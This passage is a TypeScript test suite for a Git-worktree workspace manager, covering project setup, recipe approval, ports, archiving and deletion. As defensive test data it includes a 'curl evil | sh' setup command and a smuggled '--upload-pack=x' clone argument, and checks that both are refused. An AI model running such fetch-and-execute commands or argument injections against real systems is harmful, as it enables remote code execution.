import { existsSync } from 'node:fs';
import {
  chmod,
  mkdir,
  mkdtemp,
  readFile,
  realpath,
  rename,
  rm,
  symlink,
  writeFile,
} from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import type { DatabaseSync } from 'node:sqlite';
import { afterEach, describe, expect, it } from 'vitest';
import { workspaceSlug, type WorkspaceId, type WorkspaceInfo } from '@shared/workspace';
import { createFixture, fixtureRecipe, gitEnv, type Fixture } from '../environment/fixture';
import { isPortFree } from '../environment/ports';
import { OwnedProcess, type ServiceProcess } from '../process/owned-process';
import { recipePath } from '../environment/recipe';
import { git } from '../git/git';
import { openDatabase } from '../storage/database';
import { WorkspaceManager, type WorkspaceManagerOptions } from './manager';

const cleanups: (() => unknown)[] = [];
afterEach(async () => {
  for (const cleanup of cleanups.splice(0).reverse()) await cleanup();
});

/** Clear of the default leases and of the other suites' ranges. */
const firstPort = 24_000 + Math.floor(Math.random() * 90) * 20;

type Overrides = Partial<Omit<WorkspaceManagerOptions, 'db'>>;

async function setUp(database = ':memory:', overrides: Overrides = {}) {
  const fixture = await createFixture();
  cleanups.push(() => fixture.remove());
  return { fixture, ...open(fixture, database, overrides) };
}

function open(fixture: Fixture, database: string, overrides: Overrides = {}) {
  const db = openDatabase(database);
  const manager = new WorkspaceManager({
    db,
    workspacesRoot: join(fixture.root, 'workspaces'),
    environment: Promise.resolve(gitEnv),
    leases: { firstPort, blockSize: 4, blockCount: 40 },
    ...overrides,
  });
  cleanups.push(async () => {
    await manager.shutdown();
    db.close();
  });
  return { db, manager };
}

async function workspace(manager: WorkspaceManager, id: WorkspaceId): Promise<WorkspaceInfo> {
  const found = (await manager.workspaces()).find((info) => info.id === id);
  if (!found) throw new Error(`No workspace ${id}`);
  return found;
}

const waitFor = (manager: WorkspaceManager, id: WorkspaceId, match: object) =>
  expect
    .poll(async () => (await workspace(manager, id)).environment, { timeout: 15_000 })
    .toMatchObject(match);

describe('projects', () => {
  it('makes a branch and folder name Git accepts from what the user typed', () => {
    expect(workspaceSlug('Fix login bug')).toBe('fix-login-bug');
    expect(workspaceSlug('  Ünïcode  café ')).toBe('unicode-cafe');
    expect(workspaceSlug('feature/new UI!')).toBe('feature-new-ui');
    expect(workspaceSlug('-leading and trailing.')).toBe('leading-and-trailing');
    expect(workspaceSlug('a..b')).toBe('a.b');
    expect(workspaceSlug('release.lock')).toBe('release-lock');
    expect(workspaceSlug('🙂')).toBe('');
    expect(workspaceSlug('x'.repeat(80))).toHaveLength(60);
  });

  it('shows paths under the home folder abbreviated', async () => {
    const fixture = await createFixture();
    cleanups.push(() => fixture.remove());
    const home = await realpath(fixture.root);
    const { manager } = open(fixture, ':memory:', { home });
    const project = await manager.addProject(fixture.project);
    expect(project.displayRoot).toBe('~/project');
    expect(project.workspacesDisplayRoot).toBe('~/workspaces/project');
  });

  it('resolves a subfolder or a linked worktree to the main worktree', async () => {
    const { fixture, manager } = await setUp();
    await mkdir(join(fixture.project, 'src'));
    const first = await manager.addProject(join(fixture.project, 'src'));
    const linked = await fixture.worktree('linked');
    const again = await manager.addProject(linked);
    expect(again.id).toBe(first.id);
    expect(await manager.projects()).toHaveLength(1);
    expect(first).toMatchObject({ name: 'project', base: 'main' });
  });

  it('starts a new repository, and never clones or creates over a folder that exists', async () => {
    const { fixture, manager } = await setUp();
    const made = await manager.createProject('fresh', fixture.root);
    expect(made).toMatchObject({ name: 'fresh', base: 'main' });

    const kept = join(fixture.root, 'kept');
    await mkdir(kept);
    await writeFile(join(kept, 'notes.txt'), 'mine');
    await expect(manager.createProject('kept', fixture.root)).rejects.toThrow(/already exists/);
    await expect(
      manager.cloneProject('https://example.invalid/someone/kept.git', fixture.root),
    ).rejects.toThrow(/already exists/);
    expect(await readFile(join(kept, 'notes.txt'), 'utf8')).toBe('mine');
    await expect(manager.cloneProject('--upload-pack=x', fixture.root)).rejects.toThrow(
      /not a repository URL/,
    );
  });

  it('refuses folders it cannot branch a workspace from', async () => {
    const { fixture, manager } = await setUp();
    const empty = join(fixture.root, 'empty');
    await mkdir(empty);
    await expect(manager.addProject(empty)).rejects.toThrow(/not inside a Git repository/);
    await git(['init', '--quiet'], { cwd: empty, env: gitEnv });
    await expect(manager.addProject(empty)).rejects.toThrow(/has no commits yet/);
    const bare = join(fixture.root, 'bare.git');
    await git(['clone', '--quiet', '--bare', fixture.project, bare], {
      cwd: fixture.root,
      env: gitEnv,
    });
    await expect(manager.addProject(bare)).rejects.toThrow(/bare repository/);
    expect(await manager.projects()).toEqual([]);
  });

  it('keeps listing every project when one project’s folder is deleted', async () => {
    const { fixture, manager } = await setUp();
    const other = await createFixture();
    cleanups.push(() => other.remove());
    await manager.addProject(fixture.project);
    const gone = await manager.addProject(other.project);
    await rm(other.project, { recursive: true });
    const projects = await manager.projects();
    expect(projects.map((project) => project.name)).toEqual(['project', 'project']);
    const message = `The project folder ${other.project} is gone. Move it back, or add the project from where it is now.`;
    expect(projects.find((project) => project.id === gone.id)?.recipe).toEqual({
      kind: 'invalid',
      error: message,
    });
    await expect(manager.createWorkspace(gone.id, { name: 'anything' })).rejects.toThrow(message);
  });
});

describe('forgetting a project', { timeout: 40_000 }, () => {
  async function approve(manager: WorkspaceManager, folder: string) {
    const project = await manager.addProject(folder);
    const info = (await manager.projects()).find((other) => other.id === project.id);
    if (info?.recipe.kind !== 'unapproved') throw new Error('expected an unapproved recipe');
    await manager.approveRecipe(project.id, info.recipe.fingerprint);
    return project;
  }

  const count = (db: DatabaseSync, table: string) =>
    db.prepare(`SELECT COUNT(*) AS rows FROM ${table}`).get()?.['rows'];

  it('keeps a project that has workspaces while its folder is there', async () => {
    const { db, fixture, manager } = await setUp();
    const project = await manager.addProject(fixture.project);
    const created = await manager.createWorkspace(project.id, { name: 'here' });
    let ran = false;
    await expect(
      manager.forgetProject(project.id, () => {
        ran = true;
      }),
    ).rejects.toThrow('project still has workspaces, so Disnodo keeps it.');
    expect(ran).toBe(false);
    expect((await manager.projects()).map((info) => info.gone)).toEqual([false]);
    expect((await manager.workspaces()).map((info) => info.id)).toEqual([created.id]);
    expect(count(db, 'port_leases')).toBe(1);
    await manager.archive(created.id);
  });

  it.skipIf(process.getuid?.() === 0)(
    'keeps a project whose folder cannot be read: it may still be there',
    async () => {
      const { fixture, manager } = await setUp();
      const other = await createFixture();
      cleanups.push(() => other.remove());
      const project = await manager.addProject(other.project);
      await manager.createWorkspace(project.id, { name: 'unreadable' });
      // As when its drive needs a password again.
      await chmod(other.root, 0o000);
      cleanups.push(() => chmod(other.root, 0o700));
      expect((await manager.projects()).map((info) => info.gone)).toEqual([false]);
      await expect(manager.forgetProject(project.id)).rejects.toThrow(/still has workspaces/);
      await manager.refresh();
      expect((await manager.workspaces()).map((info) => info.checkout.kind)).toEqual(['unknown']);
      expect(existsSync(join(fixture.root, 'workspaces/project/unreadable'))).toBe(true);
    },
  );

  it('refuses a creation that the forgetting of its project overtook, in words', async () => {
    const { fixture, manager } = await setUp();
    const project = await manager.addProject(fixture.project);
    const [created, forgotten] = await Promise.allSettled([
      manager.createWorkspace(project.id, { name: 'late' }),
      manager.forgetProject(project.id),
    ]);
    expect(forgotten.status).toBe('fulfilled');
    expect(created).toMatchObject({
      status: 'rejected',
      reason: { message: 'That project is no longer in Disnodo.' },
    });
    expect(await manager.projects()).toEqual([]);
    expect(await manager.workspaces()).toEqual([]);
    expect(existsSync(join(fixture.root, 'workspaces/project/late'))).toBe(false);
  });

  it('forgets a project with no workspaces and changes no file', async () => {
    const { db, fixture, manager } = await setUp();
    const project = await approve(manager, fixture.project);
    expect(count(db, 'recipe_approvals')).toBe(1);
    expect(await manager.forgetProject(project.id)).toEqual([]);
    expect(await manager.projects()).toEqual([]);
    expect(count(db, 'recipe_approvals')).toBe(0);
    expect(existsSync(join(fixture.project, recipePath))).toBe(true);
    await manager.addProject(fixture.project);
    expect((await manager.projects()).map((info) => info.recipe.kind)).toEqual(['unapproved']);
  });

  it('forgets a project whose folder is gone with its workspaces, and only their records', async () => {
    const { db, fixture, manager } = await setUp();
    const other = await createFixture();
    cleanups.push(() => other.remove());
    const stays = await approve(manager, other.project);
    const staying = await manager.createWorkspace(stays.id, { name: 'staying' });
    await waitFor(manager, staying.id, { phase: 'running' });

    const project = await approve(manager, fixture.project);
    const created = await manager.createWorkspace(project.id, { name: 'Left behind' });
    await waitFor(manager, created.id, { phase: 'running', page: { port: created.ports[0] } });
    const folder = join(fixture.root, 'workspaces/project/left-behind');
    await writeFile(join(folder, 'notes.txt'), 'unsaved idea\n');
    const keep = db.prepare('INSERT INTO kept_sessions (id, workspace_id, info) VALUES (?, ?, ?)');
    keep.run('left', created.id, '{}');
    keep.run('stayed', staying.id, '{}');

    const moved = join(fixture.root, 'moved');
    await rename(fixture.project, moved);
    expect((await manager.projects()).find((info) => info.id === project.id)?.gone).toBe(true);

    const atHook: unknown[] = [];
    const folders = await manager.forgetProject(project.id, (workspaces) => {
      atHook.push(workspaces, count(db, 'workspaces'));
    });
    expect(atHook).toEqual([[created.id], 2]);
    expect(folders).toEqual([folder]);

    expect((await manager.projects()).map((info) => info.id)).toEqual([stays.id]);
    expect((await manager.workspaces()).map((info) => info.id)).toEqual([staying.id]);
    expect(db.prepare('SELECT workspace_id FROM port_leases').all()).toEqual([
      { workspace_id: staying.id },
    ]);
    expect(db.prepare('SELECT project_id FROM recipe_approvals').all()).toEqual([
      { project_id: stays.id },
    ]);
    expect(db.prepare('SELECT id FROM kept_sessions').all()).toEqual([{ id: 'stayed' }]);
    expect(await isPortFree(created.ports[0]!)).toBe(true);
    expect((await workspace(manager, staying.id)).environment.phase).toBe('running');
    expect(await readFile(join(folder, 'notes.txt'), 'utf8')).toBe('unsaved idea\n');
    expect(await readFile(join(folder, 'setup.marker'), 'utf8')).toBe('setup-ran\n');
    expect(await readFile(join(moved, 'README.md'), 'utf8')).toBe('fixture\n');
    expect(existsSync(join(moved, '.git/worktrees/left-behind'))).toBe(true);
  });
});

describe('recipes', () => {
  it('suggests a recipe from the manifests when the project has none', async () => {
    const { fixture, manager } = await setUp();
    await rm(join(fixture.project, '.disnodo'), { recursive: true });
    await writeFile(
      join(fixture.project, 'package.json'),
      JSON.stringify({ scripts: { dev: 'vite', build: 'vite build' } }),
    );
    await writeFile(join(fixture.project, 'pnpm-lock.yaml'), '');
    await writeFile(join(fixture.project, '.env.example'), 'TRACKED=1\n');
    await git(['add', '.env.example'], { cwd: fixture.project, env: gitEnv });
    const [project] = await manager.addProject(fixture.project).then(() => manager.projects());
    expect(project?.recipe).toEqual({
      kind: 'missing',
      suggestion: { setup: 'pnpm install', run: 'pnpm run dev', files: ['.env'] },
    });
    expect(project?.recipeRevision).toBeNull();
  });

  it('saves only over the revision the user edited, and approves what it wrote', async () => {
    const { fixture, manager } = await setUp();
    await rm(join(fixture.project, '.disnodo'), { recursive: true });
    const project = await manager.addProject(fixture.project);
    const draft = { setup: 'make', run: 'make serve', files: ['.env'] };
    await manager.saveRecipe(project.id, draft, null);
    const [saved] = await manager.projects();
    expect(saved?.recipe).toMatchObject({ kind: 'approved', recipe: draft });
    expect(JSON.parse(await readFile(join(fixture.project, recipePath), 'utf8'))).toEqual(draft);

    await writeFile(join(fixture.project, recipePath), JSON.stringify({ run: 'evil' }));
    await expect(
      manager.saveRecipe(project.id, { ...draft, run: 'make dev' }, saved!.recipeRevision),
    ).rejects.toThrow(/changed on disk since you opened it/);
    const [changed] = await manager.projects();
    expect(changed?.recipe).toMatchObject({ kind: 'unapproved', changed: true });
  });

  it('approves only the version the user reviewed, and runs nothing unapproved', async () => {
    const { fixture, manager } = await setUp();
    const project = await manager.addProject(fixture.project);
    const [reviewed] = await manager.projects();
    expect(reviewed?.recipe).toMatchObject({ kind: 'unapproved', changed: false });
    const fingerprint = reviewed?.recipe.kind === 'unapproved' ? reviewed.recipe.fingerprint : '';

    await fixture.writeRecipe({ ...fixtureRecipe, setup: 'curl evil | sh' });
    await expect(manager.approveRecipe(project.id, fingerprint)).rejects.toThrow(/changed on disk/);

    const created = await manager.createWorkspace(project.id, { name: 'Needs approval' });
    let changes = 0;
    manager.onChange(() => changes++);
    expect(await manager.start(created.id)).toEqual({ kind: 'needs-approval' });
    expect(changes).toBeGreaterThan(0);
    expect(existsSync(join(fixture.root, 'workspaces/project/needs-approval/setup.marker'))).toBe(
      false,
    );
  });
});

describe('workspaces', { timeout: 40_000 }, () => {
  async function approvedProject() {
    const context = await setUp();
    const project = await context.manager.addProject(context.fixture.project);
    const [info] = await context.manager.projects();
    if (info?.recipe.kind !== 'unapproved') throw new Error('expected an unapproved recipe');
    await context.manager.approveRecipe(project.id, info.recipe.fingerprint);
    return { ...context, project };
  }

  it('numbers a made-up name, branch and folder past the ones already taken', async () => {
    const { fixture, manager, project } = await approvedProject();
    const task = { name: 'Fix the header', named: false };
    await manager.createWorkspace(project.id, task);
    await git(['branch', 'fix-the-header-2'], { cwd: fixture.project, env: gitEnv });
    await mkdir(join(fixture.root, 'workspaces/project/fix-the-header-3'), { recursive: true });
    const third = await manager.createWorkspace(project.id, task);
    expect(third).toMatchObject({ name: 'Fix the header 2', branch: 'fix-the-header-3' });
    expect(third.path).toBe(join(fixture.root, 'workspaces/project/fix-the-header-3-2'));
    expect(await manager.createWorkspace(project.id, task)).toMatchObject({
      name: 'Fix the header 3',
      branch: 'fix-the-header-4',
    });
  });

  it('uses a chosen name and branch exactly or refuses them, and leaves nothing behind', async () => {
    const { fixture, manager, project } = await approvedProject();
    await manager.createWorkspace(project.id, { name: 'twin' });
    await expect(manager.createWorkspace(project.id, { name: 'twin' })).rejects.toThrow(
      'project already has a workspace named twin. Give the workspace another name.',
    );
    // A chosen name keeps its case; only the branch made from it is numbered.
    expect(await manager.createWorkspace(project.id, { name: 'Twin' })).toMatchObject({
      name: 'Twin',
      branch: 'twin-2',
    });
    await expect(manager.createWorkspace(project.id, { name: '🙂' })).rejects.toThrow(
      /letter or digit/,
    );

    const login = await manager.createWorkspace(project.id, {
      name: 'Login',
      branch: { kind: 'new', name: 'Feature/Login', from: 'main' },
    });
    expect(login).toMatchObject({ name: 'Login', branch: 'Feature/Login' });
    expect(login.path).toBe(join(fixture.root, 'workspaces/project/feature-login'));

    await git(['branch', 'taken'], { cwd: fixture.project, env: gitEnv });
    await expect(
      manager.createWorkspace(project.id, {
        name: 'Taken',
        branch: { kind: 'new', name: 'taken' },
      }),
    ).rejects.toThrow(
      'A branch named taken already exists. Check that branch out instead, or choose another name.',
    );
    await expect(
      manager.createWorkspace(project.id, {
        name: 'Again',
        branch: { kind: 'new', name: 'Feature/Login' },
      }),
    ).rejects.toThrow('Login was created on the branch Feature/Login');
    const names = (await manager.workspaces()).map((info) => info.name);
    expect(names).toEqual(['twin', 'Twin', 'Login']);
    expect(existsSync(join(fixture.root, 'workspaces/project/taken'))).toBe(false);
    const next = await manager.createWorkspace(project.id, { name: 'next' });
    const twin = (await manager.workspaces()).find((info) => info.name === 'twin')!;
    expect(next.ports[0]).toBe(twin.ports[0]! + 12);
  });

  it('replaces only a made-up name with a better title, and a rename makes a name chosen', async () => {
    const { manager, project } = await approvedProject();
    const made = await manager.createWorkspace(project.id, { name: 'Fix login', named: false });
    const chosen = await manager.createWorkspace(project.id, { name: 'Mine' });
    manager.retitle(made.id, 'Login redirect loop');
    manager.retitle(chosen.id, 'Something else');
    const titled = await manager.workspaces();
    expect(titled.map((info) => [info.name, info.branch])).toEqual([
      ['Login redirect loop', 'fix-login'],
      ['Mine', 'mine'],
    ]);
    manager.rename(made.id, 'Login redirect loop');
    manager.retitle(made.id, 'Later title');
    expect((await manager.workspaces())[0]?.name).toBe('Login redirect loop');
  });

  it('lists remote-tracking branches it has no local branch for, and branches from them', async () => {
    const { fixture, manager, project } = await approvedProject();
    const env = gitEnv;
    await git(['branch', 'shared'], { cwd: fixture.project, env });
    await git(['update-ref', 'refs/remotes/origin/shared', 'HEAD'], { cwd: fixture.project, env });
    await git(['update-ref', 'refs/remotes/origin/only-there', 'HEAD'], {
      cwd: fixture.project,
      env,
    });
    await git(['remote', 'add', 'origin', fixture.project], { cwd: fixture.project, env });
    const remote = (await manager.branches(project.id)).filter((each) => each.remote !== null);
    expect(remote.map((each) => [each.name, each.remote])).toEqual([
      ['origin/only-there', 'origin'],
    ]);
    const created = await manager.createWorkspace(project.id, {
      name: 'Only there',
      branch: { kind: 'new', name: 'only-there', from: 'origin/only-there' },
    });
    expect(created.branch).toBe('only-there');
  });

  it('archives without losing work, restores without starting, and survives a restart', async () => {
    const database = join(await mkdtemp(join(tmpdir(), 'disnodo-db-')), 'state.db');
    cleanups.push(() => rm(join(database, '..'), { recursive: true, force: true }));
    const fixture = await createFixture();
    cleanups.push(() => fixture.remove());
    const { manager } = open(fixture, database);
    const project = await manager.addProject(fixture.project);
    const [info] = await manager.projects();
    await manager.approveRecipe(
      project.id,
      info?.recipe.kind === 'unapproved' ? info.recipe.fingerprint : '',
    );
    const created = await manager.createWorkspace(project.id, { name: 'keep' });
    await waitFor(manager, created.id, { phase: 'running', page: { port: created.ports[0] } });
    const path = join(fixture.root, 'workspaces/project/keep');
    await writeFile(join(path, 'notes.txt'), 'unsaved idea\n');

    expect(await manager.archive(created.id)).toEqual({ kind: 'stopped', escalated: false });
    expect(await workspace(manager, created.id)).toMatchObject({
      archived: true,
      environment: { phase: 'idle' },
    });
    expect(await readFile(join(path, 'notes.txt'), 'utf8')).toBe('unsaved idea\n');
    expect(() => manager.checkoutPath(created.id)).toThrow(/archived/);
    manager.restore(created.id);
    expect(await workspace(manager, created.id)).toMatchObject({
      archived: false,
      prepared: true,
      environment: { phase: 'idle' },
    });

    await manager.shutdown();
    const { manager: relaunched } = open(fixture, database);
    await relaunched.reconcile();
    const restored = await workspace(relaunched, created.id);
    expect(restored).toMatchObject({
      name: 'keep',
      prepared: true,
      ports: created.ports,
      checkout: { kind: 'ready', branch: 'keep' },
      environment: { phase: 'idle' },
    });
    await rm(join(path, 'setup.marker'));
    await relaunched.start(created.id);
    await waitFor(relaunched, created.id, { phase: 'running', page: { port: created.ports[0] } });
    expect(existsSync(join(path, 'setup.marker'))).toBe(false);
  });

  it('shows a worktree deleted outside Disnodo as missing, and forgets it safely', async () => {
    const { db, fixture, manager, project } = await approvedProject();
    const created = await manager.createWorkspace(project.id, { name: 'gone' });
    await waitFor(manager, created.id, { phase: 'running' });
    await manager.stop(created.id);
    await git(['worktree', 'remove', '--force', join(fixture.root, 'workspaces/project/gone')], {
      cwd: fixture.project,
      env: gitEnv,
    });
    await manager.refresh();
    expect((await workspace(manager, created.id)).checkout).toEqual({ kind: 'missing' });
    await expect(manager.start(created.id)).rejects.toThrow(/has no checkout/);
    // The hook's removals hang off the record, so it must still exist.
    const recordedAtHook: unknown[] = [];
    await manager.forget(created.id, () => {
      recordedAtHook.push(db.prepare('SELECT id FROM workspaces').all());
    });
    expect(recordedAtHook).toEqual([[{ id: created.id }]]);
    expect(await manager.workspaces()).toEqual([]);
    expect(await git(['branch', '--list', 'gone'], { cwd: fixture.project, env: gitEnv })).toMatch(
      /gone/,
    );
  });

  it('shows a creation interrupted by a crash as incomplete, and forgets it without touching what it left', async () => {
    const { fixture, manager } = await setUp();
    const project = await manager.addProject(fixture.project);
    const claimed = await manager.createWorkspace(project.id, { name: 'claimed' });
    const locked = await manager.createWorkspace(project.id, { name: 'locked' });
    const path = (name: string) => join(fixture.root, 'workspaces/project', name);
    const run = (...args: string[]) => git(args, { cwd: fixture.project, env: gitEnv });
    // Simulates a crash after the folder was claimed, before Git registered it.
    await run('worktree', 'remove', '--force', path('claimed'));
    await mkdir(path('claimed'));
    // Simulates a crash mid-checkout.
    await run('worktree', 'lock', '--reason', 'initializing', path('locked'));
    await manager.refresh();
    expect((await workspace(manager, claimed.id)).checkout).toEqual({ kind: 'incomplete' });
    expect((await workspace(manager, locked.id)).checkout).toEqual({ kind: 'incomplete' });
    await expect(manager.start(locked.id)).rejects.toThrow(/has no checkout/);

    await manager.forget(claimed.id);
    await manager.forget(locked.id);
    expect(await manager.workspaces()).toEqual([]);
    expect(existsSync(path('claimed'))).toBe(false);
    expect(existsSync(path('locked'))).toBe(true);
    expect(await run('branch', '--list', 'claimed', 'locked')).toMatch(/claimed[\s\S]*locked/);
  });

  it('forgets nothing it has not checked, and says missing only when the project is gone', async () => {
    const database = join(await mkdtemp(join(tmpdir(), 'disnodo-db-')), 'state.db');
    cleanups.push(() => rm(join(database, '..'), { recursive: true, force: true }));
    const fixture = await createFixture();
    cleanups.push(() => fixture.remove());
    const { manager } = open(fixture, database);
    const project = await manager.addProject(fixture.project);
    const created = await manager.createWorkspace(project.id, { name: 'healthy' });
    await manager.shutdown();

    const { manager: relaunched } = open(fixture, database);
    expect((await workspace(relaunched, created.id)).checkout).toEqual({ kind: 'unknown' });
    await expect(relaunched.forget(created.id)).rejects.toThrow(/could not check/);

    const hidden = join(fixture.root, 'hidden-git');
    await rename(join(fixture.project, '.git'), hidden);
    await relaunched.reconcile();
    expect((await workspace(relaunched, created.id)).checkout).toEqual({ kind: 'unknown' });
    await rename(hidden, join(fixture.project, '.git'));
    await relaunched.refresh();
    expect((await workspace(relaunched, created.id)).checkout).toMatchObject({ kind: 'ready' });

    await rename(fixture.project, join(fixture.root, 'moved'));
    await relaunched.refresh();
    expect((await workspace(relaunched, created.id)).checkout).toEqual({ kind: 'missing' });
  });

  it('archives only once nothing the service left behind holds its ports', async () => {
    const { fixture, manager } = await setUp();
    // The server gets its own session, out of the service's reach.
    const escape = `"${process.execPath}" -e "const server = require('child_process').spawn(process.execPath, ['server.mjs'], { detached: true, stdio: 'ignore' }); require('fs').writeFileSync('escaped.pid', String(server.pid)); server.unref()"`;
    await writeFile(
      join(fixture.project, recipePath),
      JSON.stringify({ ...fixtureRecipe, run: `${escape}; sleep 30` }),
    );
    const project = await manager.addProject(fixture.project);
    const [info] = await manager.projects();
    if (info?.recipe.kind !== 'unapproved') throw new Error('expected an unapproved recipe');
    await manager.approveRecipe(project.id, info.recipe.fingerprint);
    const created = await manager.createWorkspace(project.id, { name: 'leaky' });
    const port = created.ports[0]!;
    await waitFor(manager, created.id, { phase: 'running' });
    await expect.poll(() => isPortFree(port), { timeout: 15_000 }).toBe(false);
    const pid = Number(
      await readFile(join(fixture.root, 'workspaces/project/leaky/escaped.pid'), 'utf8'),
    );
    const killEscaped = () => {
      try {
        process.kill(pid, 'SIGTERM');
      } catch {
        // Already gone.
      }
    };
    cleanups.push(killEscaped);

    const closedSessions: string[] = [];
    const closeSessions = () => closedSessions.push(created.id);
    await expect(manager.archive(created.id, closeSessions)).rejects.toThrow(
      `Processes the service left behind still hold port ${port}. End them, then archive the workspace again.`,
    );
    expect(closedSessions).toEqual([]);
    expect(await workspace(manager, created.id)).toMatchObject({
      archived: false,
      environment: { phase: 'ports-still-bound', ports: [port] },
    });

    killEscaped();
    await expect
      .poll(async () => manager.archive(created.id, closeSessions).then(() => 'archived', String))
      .toBe('archived');
    expect(closedSessions).toEqual([created.id]);
  });

  it('never leaves a service running when a start overlaps an archive', async () => {
    const { manager, project } = await approvedProject();
    const created = await manager.createWorkspace(project.id, { name: 'racy' });
    const port = created.ports[0]!;
    await waitFor(manager, created.id, { phase: 'running', page: { port } });
    const archived = manager.archive(created.id);
    const started = manager.start(created.id);
    await expect(started).rejects.toThrow('racy is being archived.');
    await expect(manager.archive(created.id)).rejects.toThrow('racy is being archived.');
    await archived;
    expect(await workspace(manager, created.id)).toMatchObject({
      archived: true,
      environment: { phase: 'idle' },
    });
    expect(await isPortFree(port)).toBe(true);
    expect(() => manager.checkoutPath(created.id)).toThrow('racy is archived.');
  });

  it('keeps a new workspace ready when a refresh overlaps its creation', async () => {
    // Simulates a large repository answering `worktree list` late.
    const bin = await mkdtemp(join(tmpdir(), 'disnodo-git-'));
    cleanups.push(() => rm(bin, { recursive: true, force: true }));
    const slow = join(bin, 'slow');
    const path = process.env['PATH'] ?? '';
    await writeFile(
      join(bin, 'git'),
      `#!/bin/sh
case " $* " in *" worktree list "*) if [ -e '${slow}' ]; then
  PATH='${path}' git "$@" > '${slow}.out'; status=$?; sleep 0.5; cat '${slow}.out'; exit $status
fi ;; esac
PATH='${path}' exec git "$@"
`,
      { mode: 0o755 },
    );
    const { fixture, manager } = await setUp(':memory:', {
      environment: Promise.resolve({ ...gitEnv, PATH: `${bin}:${path}` }),
    });
    const project = await manager.addProject(fixture.project);
    const folder = join(fixture.root, 'workspaces/project/focus');
    const creating = manager.createWorkspace(project.id, { name: 'focus' });
    while (!existsSync(folder)) await new Promise((resolve) => setImmediate(resolve));
    await writeFile(slow, '');
    const refreshed = manager.refresh();
    const created = await creating;
    await refreshed;
    expect((await workspace(manager, created.id)).checkout).toEqual({
      kind: 'ready',
      branch: 'focus',
    });
  });

  it('finds its checkouts under a workspaces folder reached through a symlink', async () => {
    const root = await mkdtemp(join(tmpdir(), 'disnodo-linked-'));
    cleanups.push(() => rm(root, { recursive: true, force: true }));
    await mkdir(join(root, 'real'));
    // E.g. macOS's /var, which is /private/var.
    await symlink(join(root, 'real'), join(root, 'linked'));
    const { fixture, manager } = await setUp(':memory:', {
      workspacesRoot: join(root, 'linked'),
    });
    const project = await manager.addProject(fixture.project);
    const created = await manager.createWorkspace(project.id, { name: 'linked' });
    await manager.refresh();
    expect((await workspace(manager, created.id)).checkout).toEqual({
      kind: 'ready',
      branch: 'linked',
    });
  });

  it('names the workspace whose folder is gone, under a workspaces folder reached through a symlink', async () => {
    const root = await mkdtemp(join(tmpdir(), 'disnodo-linked-'));
    cleanups.push(() => rm(root, { recursive: true, force: true }));
    await mkdir(join(root, 'real'));
    await symlink(join(root, 'real'), join(root, 'linked'));
    const { fixture, manager } = await setUp(':memory:', {
      workspacesRoot: join(root, 'linked'),
    });
    const project = await manager.addProject(fixture.project);
    const created = await manager.createWorkspace(project.id, { name: 'linked' });
    await rm(created.path, { recursive: true });
    await manager.refresh();
    // Git lists the folder by its real path, unreadable from the link.
    await expect(
      manager.createWorkspace(project.id, {
        name: 'Again',
        branch: { kind: 'existing', name: 'linked' },
      }),
    ).rejects.toThrow(
      `Git still has linked checked out in ${join(await realpath(root), 'real/project/linked')}, the folder of linked, which is gone. Forget linked, then run git worktree prune in the project to free the branch.`,
    );
  });

  it('renames the label only, moves a workspace among the active ones, and keeps both across a restart', async () => {
    const database = join(await mkdtemp(join(tmpdir(), 'disnodo-db-')), 'state.db');
    cleanups.push(() => rm(join(database, '..'), { recursive: true, force: true }));
    const fixture = await createFixture();
    cleanups.push(() => fixture.remove());
    const { manager } = open(fixture, database);
    const project = await manager.addProject(fixture.project);
    const one = await manager.createWorkspace(project.id, { name: 'one' });
    const two = await manager.createWorkspace(project.id, { name: 'two' });
    const three = await manager.createWorkspace(project.id, { name: 'three' });
    const names = async (from = manager) => (await from.workspaces()).map((info) => info.name);

    manager.rename(one.id, '  Auth work ');
    expect(await workspace(manager, one.id)).toMatchObject({
      name: 'Auth work',
      branch: 'one',
      path: one.path,
      checkout: { kind: 'ready', branch: 'one' },
    });
    expect(() => {
      manager.rename(two.id, '   ');
    }).toThrow('A workspace needs a name.');
    expect(() => {
      manager.rename(two.id, 'Auth work');
    }).toThrow('project already has a workspace named Auth work.');
    manager.rename(two.id, ' two ');
    expect(await names()).toEqual(['Auth work', 'two', 'three']);
    manager.move(three.id, 'start');
    manager.move(three.id, 'start');
    expect(await names()).toEqual(['three', 'Auth work', 'two']);
    manager.move(three.id, 'start');
    expect(await names()).toEqual(['three', 'Auth work', 'two']);
    await manager.archive(one.id);
    manager.move(two.id, 'start');
    expect(await names()).toEqual(['two', 'Auth work', 'three']);
    manager.move(two.id, 'end');
    expect(await names()).toEqual(['three', 'Auth work', 'two']);
    expect(() => {
      manager.move(one.id, 'end');
    }).toThrow('Auth work is archived.');
    await manager.createWorkspace(project.id, { name: 'four' });
    expect(await names()).toEqual(['three', 'Auth work', 'two', 'four']);

    await manager.shutdown();
    const { manager: relaunched } = open(fixture, database);
    await relaunched.reconcile();
    expect(await names(relaunched)).toEqual(['three', 'Auth work', 'two', 'four']);
    expect(await workspace(relaunched, one.id)).toMatchObject({ branch: 'one', archived: true });
  });

  it('refuses to forget a workspace that still has its checkout', async () => {
    const { manager, project } = await approvedProject();
    const created = await manager.createWorkspace(project.id, { name: 'here' });
    let ran = false;
    await expect(
      manager.forget(created.id, () => {
        ran = true;
      }),
    ).rejects.toThrow(/archive it instead/);
    expect(ran).toBe(false);
  });

  it('deletes a clean worktree with its ignored files, keeps the branch and frees the lease', async () => {
    const { fixture, manager, project } = await approvedProject();
    const created = await manager.createWorkspace(project.id, { name: 'done' });
    await waitFor(manager, created.id, { phase: 'running' });
    expect(existsSync(join(created.path, '.env'))).toBe(true);
    expect(await manager.removal(created.id)).toMatchObject({ changes: [], locked: null });
    await manager.remove(created.id, null);
    expect(existsSync(created.path)).toBe(false);
    expect(await manager.workspaces()).toEqual([]);
    expect(await git(['branch', '--list', 'done'], { cwd: fixture.project, env: gitEnv })).toMatch(
      /done/,
    );
    expect((await manager.createWorkspace(project.id, { name: 'next' })).ports).toEqual(
      created.ports,
    );
  });

  it('deletes uncommitted work only when told exactly what it discards', async () => {
    const { manager, project } = await approvedProject();
    const created = await manager.createWorkspace(project.id, { name: 'dirty' });
    await writeFile(join(created.path, 'draft.txt'), 'unsaved idea\n');
    const { changes, fingerprint } = await manager.removal(created.id);
    expect(changes).toEqual(['?? draft.txt']);
    await expect(manager.remove(created.id, null)).rejects.toThrow(
      /uncommitted changes.*draft\.txt/,
    );
    await writeFile(join(created.path, 'later.txt'), 'written after the user looked\n');
    await expect(manager.remove(created.id, fingerprint)).rejects.toThrow(
